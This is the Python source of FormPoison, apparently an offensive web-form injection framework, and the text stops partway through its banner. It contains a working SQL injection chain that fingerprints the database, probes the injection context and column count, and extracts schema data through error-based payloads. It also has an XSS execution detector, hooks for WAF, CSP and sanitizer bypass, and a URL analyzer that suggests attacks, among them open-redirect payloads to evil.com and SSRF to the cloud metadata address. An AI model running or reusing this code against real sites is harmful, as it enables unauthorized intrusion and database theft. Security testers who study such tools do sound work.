import aiohttp
import socket
from datetime import datetime
import asyncio
import json
import itertools
from rich.console import Console
from rich.table import Table
import argparse
import sys
import random
from bs4 import BeautifulSoup
import re
import time
from threading import Thread, Event
import threading
from selenium import webdriver
from selenium.webdriver.common.by import By
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib3
import ssl
import signal
import subprocess
import os
import tempfile
from pathlib import Path
import html as html_module
import hashlib
from difflib import SequenceMatcher
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin
from typing import Dict, List, Optional, Tuple, Set
from functions import *
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def handle_sigint(signum, frame):
    console.print("[bold red]Received Ctrl+C. Shutting down gracefully...[/bold red]")
    sys.exit(0)

signal.signal(signal.SIGINT, handle_sigint)


def _rich_escape(text: str) -> str:
    return text.replace("[", "\\[")


def _fmt_payload(payload: str, executed: bool = False, limit: int = 60) -> str:
    # full payload when it actually fired, truncated otherwise
    if executed or len(payload) <= limit:
        return _rich_escape(payload)
    return _rich_escape(payload[:limit] + "...")


class XSSExecutionDetector:
    def __init__(self):
        self.executable_event_handlers = [
            'onerror', 'onload', 'onclick', 'onmouseover', 'onmouseout',
            'onfocus', 'onblur', 'onchange', 'onsubmit', 'onkeydown',
            'onkeyup', 'onkeypress', 'ondblclick', 'oncontextmenu',
            'oninput', 'oninvalid', 'onsearch', 'onselect', 'ontoggle',
            'onanimationend', 'onanimationstart', 'oncopy', 'oncut', 'onpaste'
        ]
        self.js_protocol_attributes = ['href', 'src', 'action', 'formaction', 'data']
        self.dangerous_svg_elements = ['use', 'animate', 'set', 'animateMotion', 'animateTransform']

    def find_executable_script_injection(self, soup, payload):
        for script in soup.find_all('script'):
            if script.get('type') and script['type'] not in ['', 'text/javascript', 'application/javascript', 'module']:
                continue
            if script.string and ('alert(' in script.string or 'confirm(' in script.string or 'prompt(' in script.string):
                parent = script.parent
                if parent and parent.name in ['textarea', 'xmp', 'noscript']:
                    continue
                script_str = str(script)
                if not ('<!--' in script_str and '-->' in script_str and 'alert(' in script_str[script_str.find('<!--'):script_str.find('-->')]):
                    return True
        return False

    def find_executable_event_handler(self, soup, payload):
        for tag in soup.find_all(True):
            for attr_name, attr_value in tag.attrs.items():
                if attr_name.lower() in self.executable_event_handlers:
                    if isinstance(attr_value, str) and ('alert(' in attr_value or 'confirm(' in attr_value or 'prompt(' in attr_value):
                        if not self._is_in_non_executable_context(tag, soup):
                            return True
                elif attr_name.lower() in self.js_protocol_attributes:
                    if isinstance(attr_value, str) and attr_value.strip().lower().startswith('javascript:'):
                        if 'alert(' in attr_value or 'confirm(' in attr_value or 'prompt(' in attr_value:
                            if not self._is_in_non_executable_context(tag, soup):
                                return True
        return False

    def find_executable_svg_xss(self, soup, payload):
        for svg in soup.find_all('svg'):
            for child in svg.find_all(True):
                for attr_name in child.attrs:
                    if attr_name.lower() in self.executable_event_handlers:
                        if 'alert(' in str(child[attr_name]):
                            return True
            for script in svg.find_all('script'):
                if script.string and 'alert(' in script.string:
                    return True
            for elem_name in self.dangerous_svg_elements:
                for elem in svg.find_all(elem_name):
                    for attr_name in elem.attrs:
                        if attr_name.lower() in self.executable_event_handlers:
                            if 'alert(' in str(elem[attr_name]):
                                return True
        return False

    def find_executable_mathml_xss(self, soup, payload):
        for math in soup.find_all('math'):
            for script in math.find_all('script'):
                if script.string and 'alert(' in script.string:
                    return True
            for tag in math.find_all(True):
                for attr_name in tag.attrs:
                    if attr_name.lower() in self.executable_event_handlers:
                        if 'alert(' in str(tag[attr_name]):
                            return True
        return False

    def find_template_injection(self, soup, payload):
        for template in soup.find_all(['template', 'noscript']):
            template.decompose()
        remaining_html = str(soup)
        dangerous_patterns = [
            '<script>alert(', 'onerror=alert(', 'onload=alert(',
            'javascript:alert(', '<img src=x onerror=alert(',
            '<svg onload=alert(', '<body onload=alert('
        ]
        for pattern in dangerous_patterns:
            if pattern in remaining_html:
                temp_soup = BeautifulSoup(remaining_html, 'html.parser')
                if (self.find_executable_script_injection(temp_soup, payload) or
                    self.find_executable_event_handler(temp_soup, payload)):
                    return True
        return False

    def _is_in_non_executable_context(self, tag, soup):
        non_executable_parents = ['textarea', 'xmp', 'noscript', 'template']
        parent = tag.parent
        while parent:
            if parent.name in non_executable_parents:
                return True
            parent = parent.parent
        tag_str = str(tag)
        if '<!--' in tag_str and '-->' in tag_str:
            comment_start = tag_str.find('<!--')
            comment_end = tag_str.find('-->')
            if comment_start < tag_str.find(str(tag)) < comment_end:
                return True
        if '<![CDATA[' in tag_str and ']]>' in tag_str:
            return True
        return False

    def is_xss_executed(self, html_content, payload, content_type=None):
        if content_type and 'html' not in content_type.lower():
            return False
        if not html_content or not payload:
            return False
        if not self._is_payload_reflected_enhanced(html_content, payload):
            return False
        try:
            soup = BeautifulSoup(html_content, 'html.parser')
            if self.find_executable_script_injection(soup, payload):
                return True
            if self.find_executable_event_handler(soup, payload):
                return True
            if self.find_executable_svg_xss(soup, payload):
                return True
            if self.find_executable_mathml_xss(soup, payload):
                return True
            if self.find_template_injection(soup, payload):
                return True
        except Exception:
            pass
        return False

    def _is_payload_reflected_enhanced(self, content, payload):
        if not payload or len(payload) < 3:
            return False
        if payload in content:
            return True
        payload_clean = re.sub(r'[%\+]', '', payload)
        content_clean = re.sub(r'[%\+]', '', content)
        if len(payload_clean) > 10 and payload_clean in content_clean:
            return True
        decoded_content = html_module.unescape(content)
        if payload in decoded_content:
            return True
        payload_parts = payload.split()
        if len(payload_parts) > 1:
            if all(part in content or part in decoded_content for part in payload_parts):
                return True
        return False


xss_detector = XSSExecutionDetector()


# ugh, finally got baseline diffs working
class ResponseDiffer:
    def __init__(self, length_threshold=0.05, similarity_threshold=0.98):
        self.length_threshold = length_threshold
        self.similarity_threshold = similarity_threshold

    def fingerprint(self, content, headers, status_code):
        content = content or ""
        soup = BeautifulSoup(content, "html.parser")
        tag_counts = {}
        for tag in soup.find_all(True):
            tag_counts[tag.name] = tag_counts.get(tag.name, 0) + 1
        text = soup.get_text(" ", strip=True)
        return {
            "status": status_code,
            "length": len(content),
            "text_length": len(text),
            "tag_counts": tag_counts,
            "tag_hash": hashlib.md5(str(sorted(tag_counts.items())).encode()).hexdigest(),
            "content_hash": hashlib.md5(content.encode("utf-8", "ignore")).hexdigest(),
            "headers_subset": {
                k: v for k, v in headers.items()
                if k.lower() in ("content-type", "location", "set-cookie",
                                 "content-length", "x-powered-by", "server")
            },
            "text_sample": text[:2000],
        }

    def compare(self, baseline, probe):
        signals = []
        score = 0.0
        if baseline["status"] != probe["status"]:
            signals.append(f"STATUS_CHANGED:{baseline['status']}->{probe['status']}")
            score += 0.3
        if baseline["length"] > 0:
            delta = abs(probe["length"] - baseline["length"]) / baseline["length"]
            if delta > self.length_threshold:
                signals.append(f"LENGTH_DELTA:{delta:.2%}")
                score += min(delta, 0.3)
        if baseline["tag_hash"] != probe["tag_hash"]:
            signals.append("TAG_STRUCTURE_CHANGED")
            score += 0.2
        b_h, p_h = baseline["headers_subset"], probe["headers_subset"]
        for key in ("Location", "Set-Cookie", "Content-Type"):
            bv = b_h.get(key) or b_h.get(key.lower())
            pv = p_h.get(key) or p_h.get(key.lower())
            if bv != pv:
                signals.append(f"HEADER_CHANGED:{key}")
                score += 0.2
        ratio = SequenceMatcher(None, baseline["text_sample"], probe["text_sample"], autojunk=False).ratio()
        if ratio < self.similarity_threshold:
            signals.append(f"TEXT_SIMILARITY:{ratio:.2%}")
            score += (1.0 - ratio) * 0.5
        return {
            "signals": signals,
            "score": round(min(score, 1.0), 3),
            "similarity": round(ratio, 3),
            "length_delta": probe["length"] - baseline["length"],
        }

    def is_anomalous(self, diff_result, min_score=0.15):
        return diff_result["score"] >= min_score


response_differ = ResponseDiffer()


class SQLiChainEngine:
    ERROR_SIGNATURES = {
        "MySQL": [
            r"you have an error in your sql syntax", r"mysql_fetch",
            r"mysql_num_rows", r"supplied argument is not a valid mysql", r"warning: mysql",
        ],
        "PostgreSQL": [
            r"postgresql.*error", r"pg_query", r"pg_exec",
            r"unterminated quoted string", r"syntax error at or near",
        ],
        "MSSQL": [
            r"microsoft ole db", r"odbc sql server driver", r"sql server.*error",
            r"unclosed quotation mark", r"incorrect syntax near",
        ],
        "Oracle": [
            r"ora-\d{4,5}", r"oracle.*error", r"quoted string not properly terminated",
        ],
        "SQLite": [
            r"sqlite.*error", r"sqlite3", r"unrecognized token", r"near \".*\": syntax error",
        ],
    }

    FINGERPRINT_PAYLOADS = [
        ("'", "single_quote"), ("\"", "double_quote"),
        ("')", "paren_single"), ("\")", "paren_double"),
        ("' AND 1=1-- -", "bool_true"), ("' AND 1=2-- -", "bool_false"),
        ("1 ORDER BY 100-- -", "order_by_probe"), ("' UNION SELECT NULL-- -", "union_probe"),
    ]

    CONTEXTS = {
        "numeric": ["1 AND 1=1-- -", "1 AND 1=2-- -"],
        "single_quote": ["' AND '1'='1", "' AND '1'='2"],
        "double_quote": ['" AND "1"="1', '" AND "1"="2'],
        "paren_single": ["') AND ('1'='1", "') AND ('1'='2"],
        "paren_double": ['") AND ("1"="1', '") AND ("1"="2'],
    }

    EXTRACTION_PAYLOADS = {
        "MySQL": [
            "' AND extractvalue(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema=database() LIMIT 1)))-- -",
            "' AND updatexml(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema=database() LIMIT 1)),1)-- -",
        ],
        "MSSQL": [
            "' AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns))-- -",
        ],
        "PostgreSQL": [
            "' AND 1=CAST((SELECT string_agg(column_name,',') FROM information_schema.columns LIMIT 1) AS int)-- -",
        ],
    }

    def __init__(self, console):
        self.console = console
        self.results = {"dbms": None, "context": None, "column_count": None, "columns": [], "error_signatures": []}

    def detect_dbms(self, content):
        content_lower = (content or "").lower()
        for dbms, patterns in self.ERROR_SIGNATURES.items():
            for pat in patterns:
                if re.search(pat, content_lower):
                    self.results["dbms"] = dbms
                    self.results["error_signatures"].append(pat)
                    return dbms
        return None

    def detect_column_count(self, responses_by_order_by):
        valid_ns = [n for n, (content, status) in responses_by_order_by.items()
                    if status < 400 and content and "error" not in content.lower()]
        if valid_ns:
            self.results["column_count"] = max(valid_ns)
            return self.results["column_count"]
        return None

    def parse_columns_from_error(self, content):
        if not content:
            return []
        columns = []
        for match in re.finditer(r"XPATH syntax error: '~([^']+)'", content):
            columns.extend(match.group(1).split(","))
        for match in re.finditer(r"Conversion failed.*?'([a-zA-Z_][a-zA-Z0-9_,]+)'", content):
            columns.extend(match.group(1).split(","))
        for match in re.finditer(r"invalid input syntax for integer: \"([^\"]+)\"", content):
            columns.extend(match.group(1).split(","))
        return [c.strip() for c in columns if c.strip()]

    def build_targeted_payloads(self):
        if not self.results["dbms"] or not self.results["columns"]:
            return []
        payloads = []
        for col in self.results["columns"][:5]:
            for tmpl in self.EXTRACTION_PAYLOADS.get(self.results["dbms"], []):
                p = tmpl.replace("column_name", col)
                payloads.append({
                    "inputField": p, "category": "SQL",
                    "targeted_vulnerability": "sql_injection",
                    "targeted_column": col, "dbms": self.results["dbms"],
                })
        return payloads

    async def run_chain(self, url, method, cookies, user_agents, proxies,
                        ssl_verify, verbose, brute_mode, max_concurrent,
                        timeout, batch_size, batch_delay):
        cookie_jar = aiohttp.CookieJar()
        for k, v in cookies.items():
            cookie_jar.update_cookies({k: v})
        headers = {"User-Agent": random.choice(user_agents) if user_agents else "FormPoison/1.0"}
        proxy = proxies.get("http") if proxies else None
        connector = None
        timeout_cfg = None
        if brute_mode:
            connector = aiohttp.TCPConnector(limit=max_concurrent, ssl=ssl_verify)
            timeout_cfg = aiohttp.ClientTimeout(total=timeout)

        async def _send(payload):
            try:
                async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=connector, timeout=timeout_cfg) as sess:
                    data = {"input": payload, "q": payload, "id": payload}
                    async with sess.request(
                        method, url,
                        data=data if method == "POST" else None,
                        params=data if method == "GET" else None,
                        headers=headers, proxy=proxy, ssl=ssl_verify,
                    ) as r:
                        return await r.text(), r.status
            except Exception:
                return "", 0

        self.console.print("[bold blue][SQLi] detecting database information...[/bold blue]")
        dbms = None
        for payload, label in self.FINGERPRINT_PAYLOADS:
            content, status = await _send(payload)
            detected = self.detect_dbms(content)
            if detected:
                dbms = detected
                self.console.print(f"[green][SQLi] DBMS: {dbms}[/green]")
                break
            if verbose:
                self.console.print(f"[dim]  {label}: status={status}, no error[/dim]")
        if not dbms:
            self.console.print("[yellow][SQLi] no DBMS detected, aborting chain[/yellow]")
            return []

        self.console.print("[bold blue][SQLi] 2/4 injection context...[/bold blue]")
        for ctx_name, payloads in self.CONTEXTS.items():
            c_true, s_true = await _send(payloads[0])
            c_false, s_false = await _send(payloads[1])
            if s_true != s_false or len(c_true) != len(c_false):
                self.results["context"] = ctx_name
                self.console.print(f"[green][SQLi] context: {ctx_name}[/green]")
                break
        if not self.results["context"]:
            self.results["context"] = "single_quote"

        self.console.print("[bold blue][SQLi] 3/4 column count...[/bold blue]")
        order_by = {}
        for n in range(1, 11):
            payload = f"1 ORDER BY {n}-- -" if self.results["context"] == "numeric" else f"' ORDER BY {n}-- -"
            content, status = await _send(payload)
            order_by[n] = (content, status)
        col_count = self.detect_column_count(order_by)
        if col_count:
            self.console.print(f"[green][SQLi] columns: {col_count}[/green]")

        self.console.print("[bold blue][SQLi] 4/4 column extraction...[/bold blue]")
        for tmpl in self.EXTRACTION_PAYLOADS.get(dbms, []):
            content, status = await _send(tmpl)
            cols = self.parse_columns_from_error(content)
            if cols:
                self.results["columns"].extend(cols)
                self.console.print(f"[green][SQLi] cols: {cols}[/green]")
                break

        targeted = self.build_targeted_payloads()
        self.console.print(f"[bold green][SQLi] {len(targeted)} targeted payloads[/bold green]")
        return targeted


class URLParameterAnalyzer:
    def __init__(self, console):
        self.console = console

    def analyze_url(self, url):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        results = {
            'url': url, 'total_params': len(params),
            'injectable_params': [], 'csp_injection_points': [],
            'waf_injection_points': [], 'open_redirect_params': [],
            'ssrf_params': [], 'sql_injection_params': []
        }
        csp_keywords = ['token', 'nonce', 'csp', 'policy', 'script', 'src', 'style', 'callback']
        waf_keywords = ['input', 'data', 'query', 'search', 'filter', 'sort', 'order']
        redirect_keywords = ['redirect', 'url', 'next', 'return', 'goto', 'target', 'continue', 'back']
        ssrf_keywords = ['url', 'path', 'proxy', 'fetch', 'request', 'endpoint', 'api', 'host']
        sql_keywords = ['id', 'user', 'query', 'search', 'filter', 'sort', 'order', 'page', 'cat']
        for param_name, param_values in params.items():
            param_lower = param_name.lower()
            param_info = {'name': param_name, 'values': param_values, 'types': []}
            if any(keyword in param_lower for keyword in csp_keywords):
                param_info['types'].append('CSP_INJECTION')
                param_info['csp_payload'] = f"&{param_name}=;script-src-elem 'unsafe-inline'"
                results['csp_injection_points'].append(param_info)
            if any(keyword in param_lower for keyword in waf_keywords):
                param_info['types'].append('WAF_BYPASS')
                results['waf_injection_points'].append(param_info)
            if any(keyword in param_lower for keyword in redirect_keywords):
                param_info['types'].append('OPEN_REDIRECT')
                results['open_redirect_params'].append(param_info)
            if any(keyword in param_lower for keyword in ssrf_keywords):
                param_info['types'].append('SSRF')
                results['ssrf_params'].append(param_info)
            if any(keyword in param_lower for keyword in sql_keywords):
                param_info['types'].append('SQL_INJECTION')
                results['sql_injection_params'].append(param_info)
            for value in param_values:
                value_lower = value.lower()
                if re.search(r'[a-z]+-[a-z]+', value_lower):
                    param_info['types'].append('CSP_LIKE_VALUE')
                if any(sep in value for sep in [';', ',', ' ', '%20', '+']):
                    param_info['types'].append('SEPARATOR_IN_VALUE')
            if param_info['types']:
                results['injectable_params'].append(param_info)
        return results

    def generate_csp_bypass_url(self, url, param_name, directive="script-src-elem", value="'unsafe-inline'"):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if param_name in params:
            original_value = params[param_name][0]
            params[param_name] = [f"{original_value};{directive} {value}"]
        new_query = urlencode(params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def display_analysis(self, results):
        if not results['injectable_params']:
            self.console.print("[yellow]No injectable parameters found in URL[/yellow]")
            return
        table = Table(title="URL Parameter Analysis")
        table.add_column("Parameter", style="cyan")
        table.add_column("Potential Vulnerabilities", style="yellow")
        table.add_column("Suggested Attack", style="red")
        for param in results['injectable_params']:
            param_name = param['name']
            vuln_types = ', '.join(param['types'])
            suggested = []
            if 'CSP_INJECTION' in param['types']:
                suggested.append(f"&{param_name}=;script-src-elem 'unsafe-inline'")
            if 'SQL_INJECTION' in param['types']:
                suggested.append(f"{param_name}=' OR 1=1 --")
            if 'OPEN_REDIRECT' in param['types']:
                suggested.append(f"&{param_name}=https://evil.com")
            if 'SSRF' in param['types']:
                suggested.append(f"&{param_name}=http://169.254.169.254/")
            table.add_row(param_name, vuln_types, '\n'.join(suggested[:2]))
        self.console.print(table)
        self.console.print(f"[bold green]Found {len(results['injectable_params'])} injectable parameters[/bold green]")
        if results['csp_injection_points']:
            self.console.print(f"[bold red]CSP Injection Points: {len(results['csp_injection_points'])}[/bold red]")
            for point in results['csp_injection_points']:
                self.console.print(f"  [yellow]-> {point['name']}: {point.get('csp_payload', '')}[/yellow]")
        if results['sql_injection_params']:
            self.console.print(f"[bold red]SQL Injection Parameters: {len(results['sql_injection_params'])}[/bold red]")
        if results['open_redirect_params']:
            self.console.print(f"[bold red]Open Redirect Parameters: {len(results['open_redirect_params'])}[/bold red]")
        if results['ssrf_params']:
            self.console.print(f"[bold red]SSRF Parameters: {len(results['ssrf_params'])}[/bold red]")


class GoScannerIntegration:
    def __init__(self):
        self.scanner_path = self.find_go_scanner()
        self.console = Console()
        self.vuln_to_payload_mapping = {
            'sql_injection': ['SQL'], 'length_validator': ['SQL', 'Java'],
            'size_validator': ['SQL', 'Java'], 'array_index_check': ['SQL', 'Java'],
            'xss': ['HTML', 'XSS'], 'equals_type_check': ['HTML', 'Java'],
            'type_casting': ['HTML', 'Java'], 'command_injection': ['Java', 'Command'],
            'file_handling': ['Java', 'Path'], 'network_io': ['Java'],
            'insecure_deserialization': ['Java', 'Serialization'],
            'reflection': ['Java'], 'serialization': ['Java'],
            'instanceof_check': ['Java'], 'null_check': ['Java'],
            'boundary_check': ['Java'], 'regex_validation': ['Java'],
            'unchecked_exception': ['Java'], 'string_concatenation': ['Java', 'SQL'],
            'date_handling': ['Java'], 'enum_usage': ['Java'],
            'annotation_usage': ['Java'], 'lambda_expression': ['Java'],
            'stream_usage': ['Java'], 'optional_usage': ['Java'],
            'concurrency': ['Java'], 'resource_management': ['Java'],
            'type_confusion': ['Java'], 'race_condition': ['Java'],
            'insecure_randomness': ['Java'], 'path_traversal': ['Path', 'Java']
        }

    def find_go_scanner(self):
        possible_paths = ['./scanner', './vulnerability-scanner',
                          '/usr/local/bin/scanner', '/usr/bin/scanner', 'scanner.exe']
        for path in possible_paths:
            if os.path.exists(path):
                return path
        try:
            result = subprocess.run(['which', 'scanner'], capture_output=True, text=True)
            if result.returncode == 0:
                return result.stdout.strip()
        except Exception:
            pass
        return None

    def run_go_scanner(self, url, max_urls=100, max_depth=3, workers=10, proxy_url=None):
        if not self.scanner_path:
            self.console.print("[bold red]Go scanner not found![/bold red]")
            self.console.print("Please compile the Go scanner first:")
            self.console.print("1. go mod init vulnerability-scanner")
            self.console.print("2. go mod tidy")
            self.console.print("3. go build -o scanner")
            self.console.print("checking basic technology instead")
            return None
        try:
            cmd = [self.scanner_path, url, str(max_urls), str(max_depth), str(workers)]
            if proxy_url:
                cmd.append(f"--proxy={proxy_url}")
            self.console.print(f"[bold green]Running Go scanner...[/bold green]")
            self.console.print("[yellow]Be patient during scan...[/yellow]")
            stop_animation = Event()

            def animation():
                spinner = itertools.cycle(['|', '/', '-', '\\'])
                start_time = time.time()
                while not stop_animation.is_set():
                    elapsed = int(time.time() - start_time)
                    minutes, seconds = divmod(elapsed, 60)
                    time_str = f"{minutes:02d}:{seconds:02d}"
                    self.console.print(f"[cyan]{next(spinner)}[/cyan] Scanning... [dim](Time: {time_str})[/dim]", end="\r")
                    time.sleep(0.2)

            animation_thread = Thread(target=animation)
            animation_thread.daemon = True
            animation_thread.start()
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=3600)
            stop_animation.set()
            if animation_thread:
                animation_thread.join(timeout=1.0)
            self.console.print(" " * 100, end="\r")
            if result.returncode == 0:
                output_lines = result.stdout.strip().split('\n')
                if output_lines:
                    report_file = output_lines[-1].strip()
                    if report_file and os.path.exists(report_file):
                        self.console.print("[green]Scan completed successfully![/green]")
                        return report_file
            else:
                self.console.print(f"[bold red]Scanner error: {result.stderr}[/bold red]")
        except subprocess.TimeoutExpired:
            stop_animation.set()
            self.console.print("[bold red]Scanner timeout after 1h![/bold red]")
        except Exception as e:
            stop_animation.set()
            self.console.print(f"[bold red]Scanner error: {e}[/bold red]")
        finally:
            stop_animation.set()
        return None

    def parse_scan_report(self, report_file):
        if not report_file:
            return None
        try:
            with open(report_file, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception:
            return None

    def generate_attack_recommendations(self, scan_report):
        recommendations = []
        if not scan_report or 'vulnerabilities' not in scan_report:
            return recommendations
        attack_mapping = {
            'sql_injection': ["SQL Injection - Standard SQLi payloads", "Blind SQL Injection", "Time-based SQL Injection"],
            'xss': ["XSS - Standard XSS payloads", "DOM-based XSS", "Stored XSS", "Reflected XSS"],
            'command_injection': ["Command Injection - OS command execution", "Remote code execution"],
            'path_traversal': ["Path Traversal - Directory traversal", "Local file inclusion"],
            'insecure_deserialization': ["Insecure Deserialization - Malicious object deserialization"],
        }
        vuln_types = set()
        for vuln in scan_report['vulnerabilities']:
            vuln_types.add(vuln['pattern'])
        for vuln_type in vuln_types:
            if vuln_type in attack_mapping:
                recommendations.extend(attack_mapping[vuln_type])
        return list(set(recommendations))

    def scan_and_analyze(self, url, max_urls=100, max_depth=3, workers=10, proxy_url=None):
        self.console.print(f"[bold blue]Starting Go scanner for: {url}[/bold blue]")
        report_file = self.run_go_scanner(url, max_urls, max_depth, workers, proxy_url)
        if not report_file:
            return [], []
        scan_report = self.parse_scan_report(report_file)
        if not scan_report:
            return [], []
        self.console.print(f"[bold green]Scan completed![/bold green]")
        recommendations = self.generate_attack_recommendations(scan_report)
        if recommendations:
            self.console.print("[bold green]Attack recommendations:[/bold green]")
            for recommendation in recommendations:
                self.console.print(f"[yellow]- {recommendation}[/yellow]")
        return scan_report, recommendations

    def map_vulnerabilities_to_payloads(self, scan_report, all_payloads):
        targeted_payloads = []
        vulnerability_categories = set()
        if not scan_report or 'vulnerabilities' not in scan_report:
            return all_payloads, vulnerability_categories
        for vuln in scan_report['vulnerabilities']:
            vuln_type = vuln['pattern']
            vulnerability_categories.add(vuln_type)
            if vuln_type in self.vuln_to_payload_mapping:
                payload_categories = self.vuln_to_payload_mapping[vuln_type]
                for payload in all_payloads:
                    if payload['category'] in payload_categories:
                        enhanced_payload = payload.copy()
                        enhanced_payload['targeted_vulnerability'] = vuln_type
                        targeted_payloads.append(enhanced_payload)
        if not targeted_payloads:
            return all_payloads, vulnerability_categories
        unique_payloads = {}
        for payload in targeted_payloads:
            key = payload['inputField']
            if key not in unique_payloads:
                unique_payloads[key] = payload
        return list(unique_payloads.values()), vulnerability_categories

    def generate_context_aware_payloads(self, scan_report, base_payloads, bypass_flags=None):
        targeted_payloads, vuln_categories = self.map_vulnerabilities_to_payloads(scan_report, base_payloads)
        enhanced_payloads = self.apply_bypass_techniques(targeted_payloads, scan_report, bypass_flags or {})
        self.console.print(f"[green]Targeted payloads: {len(enhanced_payloads)}[/green]")
        return enhanced_payloads

    def apply_bypass_techniques(self, payloads, scan_report, bypass_flags):
        enhanced_payloads = []
        for payload in payloads:
            enhanced_payloads.append(payload)
            vuln_type = payload.get('targeted_vulnerability', '')
            if bypass_flags.get('waf_bypass') and any(inj in vuln_type.lower() for inj in ['injection', 'xss', 'sql']):
                for bp in waf_bypass.generate_bypassed_payloads(payload['inputField'], 2):
                    enhanced_payload = payload.copy()
                    enhanced_payload['inputField'] = bp
                    enhanced_payload['category'] = payload['category'] + '_WAF_BYPASS'
                    enhanced_payloads.append(enhanced_payload)
            if bypass_flags.get('csp_bypass') and payload['category'] in ['HTML', 'XSS']:
                for bp in csp_bypass.generate_csp_bypass_payloads(payload['inputField'], 2):
                    enhanced_payload = payload.copy()
                    enhanced_payload['inputField'] = bp
                    enhanced_payload['category'] = payload['category'] + '_CSP_BYPASS'
                    enhanced_payloads.append(enhanced_payload)
            if bypass_flags.get('sanitizer_bypass'):
                for bp in sanitizer_bypass.generate_sanitizer_bypass_payloads(payload['inputField'], 2):
                    enhanced_payload = payload.copy()
                    enhanced_payload['inputField'] = bp
                    enhanced_payload['category'] = payload['category'] + '_SANITIZER_BYPASS'
                    enhanced_payloads.append(enhanced_payload)
        return enhanced_payloads


def detect_framework(headers, content):
    framework_detected = None
    version = None
    content_lower = content.lower() if content else ""
    framework_indicators = {
        'Express.js': {'headers': [('x-powered-by', r'express(?:\.js)?/?(\d+\.\d+\.\d+)?')], 'cookies': ['connect.sid']},
        'Laravel': {'headers': [('x-powered-by', r'laravel/?(\d+\.\d+\.\d+)?')], 'cookies': ['laravel_session']},
        'Django': {'cookies': ['csrftoken', 'sessionid'], 'content_patterns': [r'csrfmiddlewaretoken']},
        'Flask': {'cookies': ['session']},
        'ASP.NET': {'headers': [('x-powered-by', r'asp\.net'), ('x-aspnet-version', r'(\d+\.\d+\.\d+)')],
                    'content_patterns': [r'__VIEWSTATE', r'__EVENTVALIDATION']},
    }
    for framework, indicators in framework_indicators.items():
        for header_name, pattern in indicators.get('headers', []):
            if header_name in headers:
                header_value = headers[header_name].lower()
                match = re.search(pattern, header_value, re.IGNORECASE)
                if match:
                    return framework, match.group(1) if match.groups() else None
        if 'cookies' in indicators:
            cookie_header = headers.get('set-cookie', '').lower()
            for cookie_name in indicators['cookies']:
                if cookie_name.lower() in cookie_header:
                    return framework, None
    return framework_detected, version


def detect_cms(content):
    content_lower = content.lower()
    if '/wp-content/' in content_lower or '/wp-admin/' in content_lower:
        return 'WordPress', None
    elif '/media/jui/' in content_lower:
        return 'Joomla', None
    elif '/sites/default/' in content_lower:
        return 'Drupal', None
    elif '/skin/frontend/' in content_lower:
        return 'Magento', None
    elif 'shopify' in content_lower:
        return 'Shopify', None
    return None, None


def detect_libraries(content):
    libraries_detected = []
    content_lower = content.lower()
    libs = {
        'bootstrap.min.css': 'Bootstrap', 'tailwind.min.css': 'Tailwind CSS',
        'jquery.min.js': 'jQuery', 'lodash.min.js': 'Lodash',
        'materialize.min.css': 'Materialize', 'foundation.min.css': 'Foundation',
        'bulma.min.css': 'Bulma', 'semantic.min.css': 'Semantic UI',
        'moment.min.js': 'Moment.js', 'chart.min.js': 'Chart.js',
        'vue.js': 'Vue.js', 'react.js': 'React',
    }
    for key, name in libs.items():
        if key in content_lower:
            libraries_detected.append((name, None))
    return libraries_detected


def detect_server_technology(headers):
    if 'Server' in headers:
        server = headers['Server'].lower()
        if 'apache' in server:
            return 'Apache', None
        elif 'nginx' in server:
            return 'Nginx', None
        elif 'iis' in server:
            return 'IIS', None
    return None, None


def detect_cdn(headers):
    if 'Server' in headers:
        server = headers['Server'].lower()
        if 'cloudflare' in server:
            return 'Cloudflare', None
        elif 'akamai' in server:
            return 'Akamai', None
        elif 'aws' in server:
            return 'AWS CloudFront', None
    return None, None


def detect_ssl(url):
    try:
        hostname = url.split('//')[1].split('/')[0]
        context = ssl.create_default_context()
        with socket.create_connection((hostname, 443)) as sock:
            with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                cert = ssock.getpeercert()
        expire_date = datetime.strptime(cert['notAfter'], '%b %d %H:%M:%S %Y %Z')
        issuer = dict(x[0] for x in cert['issuer'])['organizationName']
        return f"Valid until {expire_date}, Issuer: {issuer}"
    except Exception:
        return None


console = Console()
go_scanner = GoScannerIntegration()
url_analyzer = URLParameterAnalyzer(console)


async def scan_website(url, headers, content):
    results = []
    framework_detected, framework_version = detect_framework(headers, content)
    if framework_detected:
        results.append(("Framework", f"{framework_detected} (v{framework_version})" if framework_version else framework_detected))
    libraries_detected = detect_libraries(content)
    if libraries_detected:
        libs_info = [f"{lib}" for lib, _ in libraries_detected]
        results.append(("Libraries", ", ".join(libs_info)))
    cms_detected, _ = detect_cms(content)
    if cms_detected:
        results.append(("CMS", cms_detected))
    server_tech, _ = detect_server_technology(headers)
    if server_tech:
        results.append(("Server Technology", server_tech))
    cdn_detected, _ = detect_cdn(headers)
    if cdn_detected:
        results.append(("CDN", cdn_detected))
    ssl_info = detect_ssl(url)
    if ssl_info:
        results.append(("SSL/TLS", ssl_info))
    return results


async def scan(url, proxies=None):
    headers = {'User-Agent': 'FormPoison 1.0.'}
    try:
        ssl_context = ssl.create_default_context()
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=ssl_context)) as session:
            async with session.get(url, headers=headers) as response:
                content = await response.text()
                headers = response.headers
                results = await scan_website(url, headers, content)
                table = Table(title="Scan Results")
                table.add_column("Category", style="cyan")
                table.add_column("Value", style="magenta")
                for category, value in results:
                    table.add_row(category, value)
                console.print(table)
    except Exception as e:
        console.print(f"[bold red]Error scanning {url}: {e}[/bold red]")


def sanitize_user_agent(user_agent):
    return re.sub(r'[^\x00-\x7F]+', '', user_agent)


def show_banner():
    staticbanner = """
  Form                                 .--.
      Poison                  ,-.------+-.|  ,-.
                  ,--=======* )"("")===)===* )
                              `-"---==-+-"|  `-"
                                       '--'
              Input fields and forms injection framework.
              Developed by: https://github.com/csshark
